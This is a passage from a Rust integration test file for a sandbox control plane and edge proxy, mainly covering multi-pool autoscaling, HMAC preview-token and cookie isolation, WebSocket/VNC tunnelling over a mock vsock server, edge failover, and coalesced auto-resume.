            "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
            body.len()
        );
        tls.write_all(resp.as_bytes()).expect("hdr");
        tls.write_all(body).expect("body");
        tls.flush().expect("flush");
    });

    let endpoint =
        mabox_control::http_client::HttpEndpoint::parse(&format!("https://127.0.0.1:{port}"))
            .expect("https endpoint");
    assert!(endpoint.use_tls);
    let (status, body) = mabox_control::http_client::request_with_ca(
        &endpoint,
        Some("tls-token"),
        "GET",
        "/v1/state",
        None,
        Duration::from_secs(5),
        Some(&ca_path),
    )
    .expect("verified HTTPS request via shared http_client");
    assert_eq!(status, 200);
    assert_eq!(body, br#"{"ok":true}"#);
    tls_server.join().expect("tls server join");
    let _ = std::fs::remove_file(&ca_path);
}

/// Oracle 13: Cloud-Agnostic Multi-Pool Isolation + Zero-Lock Active-Active Multi-Edge
/// Reverse-Tunnel Proxy (`MaboxMux` -> Firecracker `vsock:1026`) + Strict Subdomain HMAC
/// Cookie Scoping + WebSocket/noVNC RFB Streaming + 8-Way Coalesced Auto-Resume +
/// Live-Stream Rebalance/Autopause Protection + Transparent Hot-Migration Reroute.
#[test]
#[allow(clippy::too_many_lines, clippy::items_after_statements)]
fn wave8_multi_pool_edge_proxy_ws_vnc_auto_resume_and_rebalance_oracle() {
    use std::future::Future;
    use std::pin::Pin;
    use std::sync::Arc;
    use std::sync::atomic::{AtomicUsize, Ordering};

    use mabox_control::autoscaler::{AutoscalerPolicy, MultiPoolAutoscaler, StaticPoolDriver};
    use mabox_control::{
        AutopausePolicy, ControlError, ControlPlane, CreateRequest, IdempotencyKey, MemoryStore,
        NodeEvent, NodeHeartbeatMetrics, NodeId, RebalanceConfig, SandboxKey, SandboxPolicy,
        SandboxStateWire, SchedulerStrategy,
    };
    use mabox_proxy::edge_proxy::{
        EdgeProxyConfig, EdgeProxyHandle, EdgeRouteResolver, SandboxRouteInfo,
    };
    use mabox_proxy::ingress_tunnel::{
        SandboxIngressTarget, WorkerIngressRegistry, WorkerTunnelPoolHandle,
    };
    use mabox_proxy::preview_token::{PreviewTokenClaims, sign_preview_token};
    use tokio::io::{AsyncBufReadExt, AsyncReadExt, AsyncWriteExt, BufReader};
    use tokio::net::{TcpStream as TokioTcpStream, UnixListener as TokioUnixListener};

    let rt = tokio::runtime::Builder::new_multi_thread()
        .worker_threads(2)
        .enable_all()
        .build()
        .expect("tokio runtime");

    // -------------------------------------------------------------------------
    // 1) Multi-Pool Isolation + MultiPoolAutoscaler (gcp-us vs hetzner-eu)
    // -------------------------------------------------------------------------
    let mut plane = ControlPlane::new(MemoryStore::default());
    let us_1 = NodeId::new("us-worker-1").expect("us-1");
    let us_2 = NodeId::new("us-worker-2").expect("us-2");
    let eu_1 = NodeId::new("eu-baremetal-1").expect("eu-1");

    plane
        .heartbeat_with_metrics(
            us_1.clone(),
            NodeHeartbeatMetrics {
                capacity_cpu: 6,
                capacity_memory_mib: 12_288,
                physical_cpu: 4,
                physical_memory_mib: 8_192,
                host_memory_used_pct: 30,
                host_cpu_used_pct: 0,
                preempting: false,
                pool: "gcp-us".to_owned(),
                active_ingress_sandboxes: Vec::new(),
                recent_activity_sandboxes: Vec::new(),
                ..NodeHeartbeatMetrics::default()
            },
            1_000,
        )
        .expect("hb us-1");
    plane
        .heartbeat_with_metrics(
            us_2.clone(),
            NodeHeartbeatMetrics {
                capacity_cpu: 6,
                capacity_memory_mib: 12_288,
                physical_cpu: 4,
                physical_memory_mib: 8_192,
                host_memory_used_pct: 10,
                host_cpu_used_pct: 0,
                preempting: false,
                pool: "gcp-us".to_owned(),
                active_ingress_sandboxes: Vec::new(),
                recent_activity_sandboxes: Vec::new(),
                ..NodeHeartbeatMetrics::default()
            },
            1_000,
        )
        .expect("hb us-2");
    plane
        .heartbeat_with_metrics(
            eu_1.clone(),
            NodeHeartbeatMetrics {
                capacity_cpu: 8,
                capacity_memory_mib: 16_384,
                physical_cpu: 8,
                physical_memory_mib: 16_384,
                host_memory_used_pct: 5,
                host_cpu_used_pct: 0,
                preempting: false,
                pool: "hetzner-eu".to_owned(),
                active_ingress_sandboxes: Vec::new(),
                recent_activity_sandboxes: Vec::new(),
                ..NodeHeartbeatMetrics::default()
            },
            1_000,
        )
        .expect("hb eu-1");

    let mk_policy = |pool: &str| SandboxPolicy {
        pool: pool.to_owned(),
        autopause: AutopausePolicy {
            enabled: true,
            idle_ttl_ms: 5_000,
            grace_period_ms: 1_000,
        },
        ..SandboxPolicy::default()
    };
    let mk_spec = |cpu: u8, mem: u32| SandboxSpec {
        image_ref: "/rootfs.ext4".to_owned(),
        vcpu_count: cpu,
        memory_mib: mem,
        hard_ttl: None,
        lease_ttl: None,
        renewal_window: Duration::from_secs(30),
    };

    let key_vnc = SandboxKey::new("t-w8", SandboxId::new("sb-us-vnc").unwrap()).unwrap();
    let key_idle = SandboxKey::new("t-w8", SandboxId::new("sb-us-idle").unwrap()).unwrap();
    let key_eu = SandboxKey::new("t-w8", SandboxId::new("sb-eu-api").unwrap()).unwrap();

    plane
        .create_with_policy(
            CreateRequest {
                key: key_vnc.clone(),
                spec: mk_spec(3, 2048),
                idempotency_key: IdempotencyKey::new("cr-vnc").unwrap(),
                now_unix_ms: 1_000,
            },
            mk_policy("gcp-us"),
        )
        .expect("create sb-us-vnc");
    plane
        .create_with_policy(
            CreateRequest {
                key: key_idle.clone(),
                spec: mk_spec(2, 2048),
                idempotency_key: IdempotencyKey::new("cr-idle").unwrap(),
                now_unix_ms: 1_000,
            },
            mk_policy("gcp-us"),
        )
        .expect("create sb-us-idle");
    plane
        .create_with_policy(
            CreateRequest {
                key: key_eu.clone(),
                spec: mk_spec(1, 512),
                idempotency_key: IdempotencyKey::new("cr-eu").unwrap(),
                now_unix_ms: 1_000,
            },
            mk_policy("hetzner-eu"),
        )
        .expect("create sb-eu-api");

    // Fail-closed cross-pool assignment must be rejected!
    let cross_err = plane
        .assign_node(
            &key_vnc,
            &eu_1,
            1,
            IdempotencyKey::new("bad-cross-pool").unwrap(),
        )
        .expect_err("cross-pool assignment must fail closed");
    assert!(matches!(cross_err, ControlError::InvalidNodeState(_)));

    // Pool-scoped scheduling for hetzner-eu only sees eu-1.
    let picked_eu = plane
        .state()
        .unwrap()
        .select_node_for_spec_with_strategy_in_pool(
            1,
            512,
            1_000,
            60_000,
            SchedulerStrategy::MostLoaded,
            Some("hetzner-eu"),
        )
        .expect("eu candidate");
    assert_eq!(picked_eu.id, eu_1.as_str());

    // Place BOTH sb-us-vnc (3 vCPU) and sb-us-idle (2 vCPU) on us-1 -> 5/4 physical (mild sponge).
    for (idx, (key, sb_name)) in [(&key_vnc, "sb-us-vnc"), (&key_idle, "sb-us-idle")]
        .into_iter()
        .enumerate()
    {
        let cmd = plane
            .assign_node(
                key,
                &us_1,
                1,
                IdempotencyKey::new(format!("asgn-us-{idx}")).unwrap(),
            )
            .expect("assign us-1");
        plane
            .apply_node_event_at(
                key,
                NodeEvent {
                    operation_id: cmd.operation_id,
                    sandbox: sb_name.to_owned(),
                    generation: cmd.generation,
                    fence_token: cmd.fence_token,
                    observed: SandboxStateWire::Running,
                    checkpoint: None,
                    error: None,
                    attestation: None,
                },
                1_100,
            )
            .expect("running us-1");
    }

    // MultiPoolAutoscaler independently reconciles gcp-us (overcommitted -> scale up / rebalance)
    // vs hetzner-eu (StaticPoolDriver -> 0 cloud scale-up).
    let mut multi_auto = MultiPoolAutoscaler::new();
    multi_auto.register_pool(
        "gcp-us",
        AutoscalerPolicy {
            min_nodes: 1,
            max_nodes: 4,
            node_vcpu: 4,
            node_memory_mib: 8_192,
            scale_up_on_overcommit: true,
            ..AutoscalerPolicy::default()
        },
        Box::new(StaticPoolDriver::new(
            vec!["us-worker-1".to_owned(), "us-worker-2".to_owned()],
            "us-central1-a",
            "c3-highcpu-4",
        )),
    );
    multi_auto.register_pool(
        "hetzner-eu",
        AutoscalerPolicy {
            min_nodes: 1,
            max_nodes: 1,
            node_vcpu: 8,
            node_memory_mib: 16_384,
            ..AutoscalerPolicy::default()
        },
        Box::new(StaticPoolDriver::new(
            vec!["eu-baremetal-1".to_owned()],
            "fsn1",
            "hetzner-ax102",
        )),
    );
    let pool_decisions = multi_auto
        .reconcile_all(&plane.state().unwrap(), 2_000)
        .expect("multi pool reconcile");
    assert_eq!(pool_decisions["hetzner-eu"].scale_up_count, 0);
    assert!(pool_decisions["gcp-us"].trigger_rebalance);

    // -------------------------------------------------------------------------
    // 2) Real Firecracker `vsock:1026` Mock Server + Active-Active Multi-Edge HA
    // -------------------------------------------------------------------------
    let vsock_path = PathBuf::from(format!("/tmp/mabox-w8-{}.vsock", std::process::id()));
    let _ = std::fs::remove_file(&vsock_path);
    let vsock_path_for_srv = vsock_path.clone();

    struct MockControlResolver {
        routes: papaya::HashMap<String, SandboxRouteInfo>,
        resume_calls: AtomicUsize,
        worker1_reg: Arc<WorkerIngressRegistry>,
        vsock_path: PathBuf,
    }

    impl EdgeRouteResolver for MockControlResolver {
        fn lookup_route<'a>(
            &'a self,
            sandbox_id: &'a str,
        ) -> Pin<Box<dyn Future<Output = Result<Option<SandboxRouteInfo>, String>> + Send + 'a>>
        {
            Box::pin(async move {
                let guard = self.routes.pin();
                Ok(guard.get(sandbox_id).cloned())
            })
        }

        fn trigger_resume<'a>(
            &'a self,
            route: &'a SandboxRouteInfo,
        ) -> Pin<Box<dyn Future<Output = Result<(), String>> + Send + 'a>> {
            Box::pin(async move {
                self.resume_calls.fetch_add(1, Ordering::AcqRel);
                tokio::time::sleep(Duration::from_millis(60)).await;
                self.worker1_reg.register(
                    route.sandbox.clone(),
                    SandboxIngressTarget::firecracker_vsock(self.vsock_path.clone()),
                );
                let mut resumed = route.clone();
                resumed.observed = "running".to_owned();
                resumed.assigned_node = Some("us-worker-1".to_owned());
                resumed.revision += 1;
                self.routes.pin().insert(route.sandbox.clone(), resumed);
                Ok(())
            })
        }
    }

    rt.block_on(async {
        // Spawn mock Firecracker guest vsock mux supporting HTTP (3000), WebSocket/VNC (6080),
        // and raw TCP (5900) over `CONNECT 1026\n` + 2-byte big-endian guest port.
        let unix_listener = TokioUnixListener::bind(&vsock_path_for_srv).expect("bind mock vsock");
        let vsock_task = tokio::spawn(async move {
            loop {
                let Ok((stream, _)) = unix_listener.accept().await else {
                    break;
                };
                tokio::spawn(async move {
                    let mut reader = BufReader::new(stream);
                    let mut connect_line = String::new();
                    if reader.read_line(&mut connect_line).await.unwrap_or(0) == 0 {
                        return;
                    }
                    if connect_line.trim() != "CONNECT 1026" {
                        return;
                    }
                    let mut sock = reader.into_inner();
                    if sock.write_all(b"OK 42000\n").await.is_err() {
                        return;
                    }
                    let mut port_buf = [0_u8; 2];
                    if sock.read_exact(&mut port_buf).await.is_err() {
                        return;
                    }
                    let guest_port = u16::from_be_bytes(port_buf);
                    match guest_port {
                        3000 => {
                            let mut buf = [0_u8; 4096];
                            let Ok(n) = sock.read(&mut buf).await else {
                                return;
                            };
                            let req_str = String::from_utf8_lossy(&buf[..n]);
                            let first_line = req_str.lines().next().unwrap_or("");
                            let cookie_line = req_str
                                .lines()
                                .find(|l| l.to_ascii_lowercase().starts_with("cookie:"))
                                .unwrap_or("cookie: <none>");
                            let body = format!("guest-ok|{first_line}|{cookie_line}");
                            let resp = format!(
                                "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                                body.len()
                            );
                            let _ = sock.write_all(resp.as_bytes()).await;
                            let _ = sock.shutdown().await;
                        }
                        6080 => {
                            // WebSocket 101 Switching Protocols + binary noVNC/KasmVNC RFB echo.
                            let mut buf = [0_u8; 2048];
                            let Ok(n) = sock.read(&mut buf).await else {
                                return;
                            };
                            if n == 0 {
                                return;
                            }
                            let _ = sock
                                .write_all(
                                    b"HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: mock-accept\r\n\r\n",
                                )
                                .await;
                            let mut frame = [0_u8; 4096];
                            while let Ok(read_n) = sock.read(&mut frame).await {
                                if read_n == 0 {
                                    break;
                                }
                                if sock.write_all(&frame[..read_n]).await.is_err() {
                                    break;
                                }
                            }
                        }
                        5900 => {
                            // Raw TCP echo (exercised via HTTP CONNECT tunnel).
                            let mut buf = [0_u8; 1024];
                            while let Ok(n) = sock.read(&mut buf).await {
                                if n == 0 {
                                    break;
                                }
                                if sock.write_all(&buf[..n]).await.is_err() {
                                    break;
                                }
                            }
                        }
                        _ => {}
                    }
                });
            }
        });

        let signing_secret = "oracle13-hmac-secret";
        let worker1_reg = Arc::new(WorkerIngressRegistry::new());
        worker1_reg.register(
            "sb-us-vnc".to_owned(),
            SandboxIngressTarget::firecracker_vsock(vsock_path.clone()),
        );

        let resolver = Arc::new(MockControlResolver {
            routes: papaya::HashMap::new(),
            resume_calls: AtomicUsize::new(0),
            worker1_reg: Arc::clone(&worker1_reg),
            vsock_path: vsock_path.clone(),
        });
        resolver.routes.pin().insert(
            "sb-us-vnc".to_owned(),
            SandboxRouteInfo {
                tenant: "t-w8".to_owned(),
                sandbox: "sb-us-vnc".to_owned(),
                pool: "gcp-us".to_owned(),
                desired: None,
                observed: "running".to_owned(),
                assigned_node: Some("us-worker-1".to_owned()),
                revision: 2,
                runtime_generation: 1,
                fence_token: 1,
                connection_parking: mabox_proxy::ConnectionParkingConfig::default(),
            },
        );
        resolver.routes.pin().insert(
            "sb-us-idle".to_owned(),
            SandboxRouteInfo {
                tenant: "t-w8".to_owned(),
                sandbox: "sb-us-idle".to_owned(),
                pool: "gcp-us".to_owned(),
                desired: None,
                observed: "paused".to_owned(),
                assigned_node: None,
                revision: 3,
                runtime_generation: 1,
                fence_token: 2,
                connection_parking: mabox_proxy::ConnectionParkingConfig::default(),
            },
        );

        let edge_cfg = EdgeProxyConfig {
            pool: "gcp-us".to_owned(),
            preview_domain: "mabox.dev".to_owned(),
            preview_signing_secret: Some(signing_secret.to_owned()),
            node_registration_token: Some("edge-secret-13".to_owned()),
            route_cache_ttl: Duration::from_secs(30),
            auto_resume: true,
            auto_resume_timeout: Duration::from_secs(5),
            ..EdgeProxyConfig::default()
        };

        // Start TWO independent Edge proxies (Active-Active Multi-Edge HA).
        let edge_a = EdgeProxyHandle::bind(
            "127.0.0.1:0".parse().unwrap(),
            "127.0.0.1:0".parse().unwrap(),
            edge_cfg.clone(),
            Arc::clone(&resolver) as Arc<dyn EdgeRouteResolver>,
        )
        .await
        .expect("bind edge-a");
        let edge_b = EdgeProxyHandle::bind(
            "127.0.0.1:0".parse().unwrap(),
            "127.0.0.1:0".parse().unwrap(),
            edge_cfg,
            Arc::clone(&resolver) as Arc<dyn EdgeRouteResolver>,
        )
        .await
        .expect("bind edge-b");

        // ONE worker dials BOTH Edge-A and Edge-B simultaneously!
        let mut worker1_pool = WorkerTunnelPoolHandle::spawn(
            vec![
                edge_a.tunnel_addr().to_string(),
                edge_b.tunnel_addr().to_string(),
            ],
            "us-worker-1".to_owned(),
            "gcp-us".to_owned(),
            "edge-secret-13".to_owned(),
            Duration::from_millis(50),
            Arc::clone(&worker1_reg),
        )
        .expect("spawn active-active worker tunnel pool");
        assert_eq!(worker1_pool.endpoint_count(), 2);

        // Wait until BOTH edges have registered us-worker-1.
        let deadline = tokio::time::Instant::now() + Duration::from_secs(5);
        while edge_a.tunnel_registry().get("us-worker-1").is_none()
            || edge_b.tunnel_registry().get("us-worker-1").is_none()
        {
            assert!(
                tokio::time::Instant::now() < deadline,
                "us-worker-1 failed to connect to both Active-Active edges"
            );
            tokio::time::sleep(Duration::from_millis(15)).await;
        }

        // Helper for single HTTP/1.1 exchange against an edge proxy.
        async fn send_http(addr: std::net::SocketAddr, raw: &str) -> String {
            let mut tcp = TokioTcpStream::connect(addr).await.expect("connect edge");
            tcp.write_all(raw.as_bytes()).await.expect("write req");
            let mut resp = Vec::new();
            let _ = tcp.read_to_end(&mut resp).await;
            String::from_utf8_lossy(&resp).into_owned()
        }

        // ---------------------------------------------------------------------
        // 3) Strict Subdomain Isolation & HMAC Preview Token Security
        // ---------------------------------------------------------------------
        // 3a. Missing token -> 401 Unauthorized.
        let unauth = send_http(
            edge_a.public_addr(),
            "GET /hello HTTP/1.1\r\nHost: 3000-sb-us-vnc.gcp-us.mabox.dev\r\nConnection: close\r\n\r\n",
        )
        .await;
        assert!(unauth.starts_with("HTTP/1.1 401"), "got: {unauth}");

        // 3b. Token signed for WRONG port (6080 instead of 3000) -> 403 Forbidden.
        let exp = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_secs()
            + 300;
        let wrong_port_tok = sign_preview_token(
            signing_secret,
            &PreviewTokenClaims::preview("t-w8", "sb-us-vnc", 6080, "gcp-us", exp),
        )
        .expect("sign wrong port");
        let forbidden = send_http(
            edge_a.public_addr(),
            &format!(
                "GET /hello?mabox_token={wrong_port_tok} HTTP/1.1\r\nHost: 3000-sb-us-vnc.gcp-us.mabox.dev\r\nConnection: close\r\n\r\n"
            ),
        )
        .await;
        assert!(forbidden.starts_with("HTTP/1.1 403"), "got: {forbidden}");

        // 3c. Valid query token -> 302 Found stripping secret + host-only Set-Cookie (NO Domain=!).
        let valid_http_tok = sign_preview_token(
            signing_secret,
            &PreviewTokenClaims::preview("t-w8", "sb-us-vnc", 3000, "gcp-us", exp),
        )
        .expect("sign valid http");
        let redirect = send_http(
            edge_a.public_addr(),
            &format!(
                "GET /hello?user=1&mabox_token={valid_http_tok} HTTP/1.1\r\nHost: 3000-sb-us-vnc.gcp-us.mabox.dev\r\nConnection: close\r\n\r\n"
            ),
        )
        .await;
        assert!(redirect.starts_with("HTTP/1.1 302"), "got: {redirect}");
        assert!(redirect.contains("Location: /hello?user=1\r\n"));
        assert!(redirect.contains("Set-Cookie: mabox_preview="));
        assert!(redirect.contains("HttpOnly"));
        assert!(
            !redirect.to_ascii_lowercase().contains("domain="),
            "preview cookie MUST be strictly host-only (no Domain=): {redirect}"
        );

        // 3d. Replaying with host-only cookie -> 200 OK AND mabox_preview stripped before guest!
        let ok_resp = send_http(
            edge_a.public_addr(),
            &format!(
                "GET /hello?user=1 HTTP/1.1\r\nHost: 3000-sb-us-vnc.gcp-us.mabox.dev\r\nCookie: session=ok; mabox_preview={valid_http_tok}\r\nConnection: close\r\n\r\n"
            ),
        )
        .await;
        assert!(ok_resp.starts_with("HTTP/1.1 200"), "got: {ok_resp}");
        assert!(ok_resp.contains("guest-ok|GET /hello?user=1 HTTP/1.1|"));
        assert!(ok_resp.contains("session=ok"), "user cookie must survive: {ok_resp}");
        assert!(
            !ok_resp.contains("mabox_preview"),
            "mabox_preview cookie must NEVER leak to untrusted guest app: {ok_resp}"
        );

        // ---------------------------------------------------------------------
        // 4) Live WebSocket/noVNC RFB Stream + Live-Stream Rebalance/Autopause Protection
        // ---------------------------------------------------------------------
        let mut ws_tcp = TokioTcpStream::connect(edge_a.public_addr())
            .await
            .expect("connect edge-a ws");
        let ws_req = format!(
            "GET /websockify HTTP/1.1\r\nHost: 6080-sb-us-vnc.gcp-us.mabox.dev\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\nSec-WebSocket-Version: 13\r\nCookie: mabox_preview={wrong_port_tok}\r\n\r\n"
        );
        ws_tcp.write_all(ws_req.as_bytes()).await.expect("write ws");
        let mut hdr_buf = [0_u8; 512];
        let hdr_n = ws_tcp.read(&mut hdr_buf).await.expect("read 101");
        let hdr_str = String::from_utf8_lossy(&hdr_buf[..hdr_n]);
        assert!(hdr_str.starts_with("HTTP/1.1 101"), "expected 101, got: {hdr_str}");

        // Stream binary noVNC/KasmVNC RFB handshake + framebuffer bytes bidirectionally.
        let rfb_payload = b"RFB 003.008\n\x00\x01\x02\x03frame-bytes";
        ws_tcp.write_all(rfb_payload).await.expect("write rfb");
        let mut rfb_echo = vec![0_u8; rfb_payload.len()];
        ws_tcp.read_exact(&mut rfb_echo).await.expect("read rfb echo");
        assert_eq!(rfb_echo, rfb_payload);

        // WHILE THE VNC STREAM IS STILL OPEN:
        // Worker reports `active_ingress_sandboxes = ["sb-us-vnc"]` on heartbeat.
        let active_live = worker1_reg.active_sandbox_ids();
        assert_eq!(active_live, vec!["sb-us-vnc".to_owned()]);

        plane
            .heartbeat_with_metrics(
                us_1.clone(),
                NodeHeartbeatMetrics {
                    capacity_cpu: 6,
                    capacity_memory_mib: 12_288,
                    physical_cpu: 4,
                    physical_memory_mib: 8_192,
                    host_memory_used_pct: 30,
                    host_cpu_used_pct: 0,
                    preempting: false,
                    pool: "gcp-us".to_owned(),
                    active_ingress_sandboxes: active_live,
                    recent_activity_sandboxes: Vec::new(),
                    ..NodeHeartbeatMetrics::default()
                },
                10_000,
            )
            .expect("hb us-1 active ingress");

        // Rebalance sees us-1 overcommitted (5/4 vCPU), MUST skip live VNC `sb-us-vnc`,
        // and MUST pick ONLY `sb-us-idle` targeting same-pool `us-2` (NEVER `eu-1`!).
        let rebal_plans = plane.state().unwrap().plan_rebalance(&RebalanceConfig {
            now_unix_ms: 10_000,
            ..RebalanceConfig::default()
        });
        assert_eq!(rebal_plans.len(), 1);
        assert_eq!(rebal_plans[0].migration.sandbox, "sb-us-idle");
        assert_eq!(rebal_plans[0].migration.target_node, us_2.as_str());

        // Autopause (both sandboxes idle > 5s TTL) MUST ALSO skip live VNC `sb-us-vnc`!
        let autopaused = plane.reconcile_autopause(20_000).expect("autopause");
        assert_eq!(autopaused.len(), 1);
        assert_eq!(autopaused[0].sandbox.key.sandbox.as_str(), "sb-us-idle");
        plane
            .apply_node_event_at(
                &key_idle,
                NodeEvent {
                    operation_id: autopaused[0].operation_id.clone(),
                    sandbox: "sb-us-idle".to_owned(),
                    generation: autopaused[0].sandbox.runtime_generation,
                    fence_token: autopaused[0].sandbox.fence_token,
                    observed: SandboxStateWire::Paused,
                    checkpoint: Some(mabox_control::CheckpointRef {
                        source_sandbox: "sb-us-idle".to_owned(),
                        checkpoint_id: "autopause-20000".to_owned(),
                    }),
                    error: None,
                    attestation: None,
                },
                20_100,
            )
            .expect("apply paused event for sb-us-idle");

        // Close the VNC stream -> active_ingress_sandboxes drains to empty -> sb-us-vnc becomes eligible!
        drop(ws_tcp);
        let drain_deadline = tokio::time::Instant::now() + Duration::from_secs(3);
        while !worker1_reg.active_sandbox_ids().is_empty() {
            assert!(tokio::time::Instant::now() < drain_deadline);
            tokio::time::sleep(Duration::from_millis(15)).await;
        }
        plane
            .heartbeat_with_metrics(
                us_1.clone(),
                NodeHeartbeatMetrics {
                    capacity_cpu: 6,
                    capacity_memory_mib: 12_288,
                    physical_cpu: 4,
                    physical_memory_mib: 8_192,
                    host_memory_used_pct: 30,
                    host_cpu_used_pct: 0,
                    preempting: false,
                    pool: "gcp-us".to_owned(),
                    active_ingress_sandboxes: Vec::new(),
                    recent_activity_sandboxes: Vec::new(),
                    ..NodeHeartbeatMetrics::default()
                },
                21_000,
            )
            .expect("hb us-1 drained");
        let autopaused_after = plane.reconcile_autopause(21_000).expect("autopause after close");
        assert_eq!(autopaused_after.len(), 1);
        assert_eq!(autopaused_after[0].sandbox.key.sandbox.as_str(), "sb-us-vnc");

        // ---------------------------------------------------------------------
        // 5) Active-Active Failover (Kill Edge-A -> Edge-B serves immediately!) + Raw CONNECT TCP
        // ---------------------------------------------------------------------
        edge_a.shutdown();
        let failover_resp = send_http(
            edge_b.public_addr(),
            &format!(
                "GET /after-failover HTTP/1.1\r\nHost: 3000-sb-us-vnc.gcp-us.mabox.dev\r\nCookie: mabox_preview={valid_http_tok}\r\nConnection: close\r\n\r\n"
            ),
        )
        .await;
        assert!(failover_resp.starts_with("HTTP/1.1 200"), "got: {failover_resp}");
        assert!(failover_resp.contains("guest-ok|GET /after-failover HTTP/1.1|"));

        // Raw TCP CONNECT tunnel through Edge-B -> vsock:1026 -> guest port 5900!
        let connect_tok = sign_preview_token(
            signing_secret,
            &PreviewTokenClaims::preview("t-w8", "sb-us-vnc", 5900, "gcp-us", exp),
        )
        .expect("sign connect");
        let mut conn_tcp = TokioTcpStream::connect(edge_b.public_addr())
            .await
            .expect("connect edge-b raw");
        conn_tcp
            .write_all(
                format!(
                    "CONNECT sb-us-vnc:5900 HTTP/1.1\r\nHost: sb-us-vnc:5900\r\nX-Mabox-Preview-Token: {connect_tok}\r\n\r\n"
                )
                .as_bytes(),
            )
            .await
            .expect("write connect");
        let mut conn_hdr = [0_u8; 256];
        let cn = conn_tcp.read(&mut conn_hdr).await.expect("read 200");
        assert!(
            String::from_utf8_lossy(&conn_hdr[..cn]).starts_with("HTTP/1.1 200"),
            "CONNECT tunnel failed"
        );
        conn_tcp.write_all(b"raw-tcp-vnc-ok").await.expect("write raw");
        let mut raw_echo = [0_u8; 14];
        conn_tcp.read_exact(&mut raw_echo).await.expect("read raw");
        assert_eq!(&raw_echo, b"raw-tcp-vnc-ok");
        drop(conn_tcp);

        // ---------------------------------------------------------------------
        // 6) 8-Way Coalesced Auto-Resume + Stale-Cache Transparent Hot-Migration Reroute
        // ---------------------------------------------------------------------
        let idle_tok = sign_preview_token(
            signing_secret,
            &PreviewTokenClaims::preview("t-w8", "sb-us-idle", 3000, "gcp-us", exp),
        )
        .expect("sign idle");
        let mut wake_handles = Vec::with_capacity(8);
        for idx in 0..8 {
            let addr = edge_b.public_addr();
            let tok = idle_tok.clone();
            wake_handles.push(tokio::spawn(async move {
                send_http(
                    addr,
                    &format!(
                        "GET /wake-{idx} HTTP/1.1\r\nHost: 3000-sb-us-idle.gcp-us.mabox.dev\r\nCookie: mabox_preview={tok}\r\nConnection: close\r\n\r\n"
                    ),
                )
                .await
            }));
        }
        for (idx, h) in wake_handles.into_iter().enumerate() {
            let resp = h.await.expect("wake join");
            assert!(
                resp.starts_with("HTTP/1.1 200") && resp.contains(&format!("GET /wake-{idx}")),
                "wake {idx} failed: {resp}"
            );
        }
        assert_eq!(
            resolver.resume_calls.load(Ordering::Acquire),
            1,
            "8 concurrent requests to a Paused sandbox must coalesce into exactly 1 restore"
        );

        // Simulate hot migration of `sb-us-idle` from us-worker-1 -> us-worker-2 while
        // Edge-B's 30s route cache STILL points to us-worker-1!
        let worker2_reg = Arc::new(WorkerIngressRegistry::new());
        worker2_reg.register(
            "sb-us-idle".to_owned(),
            SandboxIngressTarget::firecracker_vsock(vsock_path.clone()),
        );
        let mut worker2_pool = WorkerTunnelPoolHandle::spawn(
            vec![edge_b.tunnel_addr().to_string()],
            "us-worker-2".to_owned(),
            "gcp-us".to_owned(),
            "edge-secret-13".to_owned(),
            Duration::from_millis(50),
            Arc::clone(&worker2_reg),
        )
        .expect("spawn worker2");
        let w2_deadline = tokio::time::Instant::now() + Duration::from_secs(5);
        while edge_b.tunnel_registry().get("us-worker-2").is_none() {
            assert!(tokio::time::Instant::now() < w2_deadline);
            tokio::time::sleep(Duration::from_millis(15)).await;
        }
        worker1_reg.unregister("sb-us-idle");
        resolver.routes.pin().insert(
            "sb-us-idle".to_owned(),
            SandboxRouteInfo {
                tenant: "t-w8".to_owned(),
                sandbox: "sb-us-idle".to_owned(),
                pool: "gcp-us".to_owned(),
                desired: None,
                observed: "running".to_owned(),
                assigned_node: Some("us-worker-2".to_owned()),
                revision: 5,
                runtime_generation: 2,
                fence_token: 4,
                connection_parking: mabox_proxy::ConnectionParkingConfig::default(),
            },
        );

        let rerouted = send_http(
            edge_b.public_addr(),
            &format!(
                "GET /after-migration HTTP/1.1\r\nHost: 3000-sb-us-idle.gcp-us.mabox.dev\r\nCookie: mabox_preview={idle_tok}\r\nConnection: close\r\n\r\n"
            ),
        )
        .await;
        assert!(
            rerouted.starts_with("HTTP/1.1 200") && rerouted.contains("GET /after-migration"),
            "stale-cache hot-migration reroute failed: {rerouted}"
        );
        assert!(
            edge_b.stats().reroute_retries >= 1,
            "edge must record transparent reroute retry"
        );

        worker1_pool.shutdown();
        worker2_pool.shutdown();
        edge_b.shutdown();
        vsock_task.abort();
    });
    let _ = std::fs::remove_file(&vsock_path);
}

/// Oracle 14 (Wave 9): End-to-end Zero-DB Edge Data Plane (`exec`, chunked NDJSON
/// `exec/stream`, native `fs/{write,stat,read,list}`, RFC 6455 WebSocket bidirectional
/// interactive `pty`) + Ironclad Preview/Agent Scope Isolation + Dynamic `1->2->1`
/// Edge Discovery & Tunnel Reconciliation + Concurrent GCE `bulkInsert` Batch Scaling.
#[test]
#[allow(clippy::too_many_lines, clippy::items_after_statements)]
fn wave9_zero_db_edge_dataplane_dynamic_edge_discovery_and_bulk_insert_oracle() {
    use std::future::Future;
    use std::io::{Read as _, Write as _};
    use std::pin::Pin;
    use std::sync::Arc;
    use std::sync::atomic::{AtomicUsize, Ordering};

    use mabox_control::autoscaler::{
        CloudWorkerDriver, GceWorkerConfig, GceWorkerDriver, ScaleUpRole,
    };
    use mabox_guest_agent::GuestAgent;
    use mabox_proxy::edge_agent::compute_ws_accept;
    use mabox_proxy::edge_proxy::{
        EdgeHeartbeatReport, EdgeProxyConfig, EdgeProxyHandle, EdgeRegistrationConfig,
        EdgeRouteResolver, SandboxRouteInfo,
    };
    use mabox_proxy::ingress_tunnel::{
        SandboxIngressTarget, WorkerIngressRegistry, WorkerTunnelPoolHandle,
    };
    use mabox_proxy::preview_token::{PreviewTokenClaims, sign_preview_token};
    use papaya::HashMap as LockFreeMap;
    use tokio::io::{AsyncBufReadExt, AsyncReadExt, AsyncWriteExt, BufReader};
    use tokio::net::{TcpStream as TokioTcpStream, UnixListener as TokioUnixListener};

    let rt = tokio::runtime::Builder::new_multi_thread()
        .worker_threads(2)
        .enable_all()
        .build()
        .expect("tokio rt");

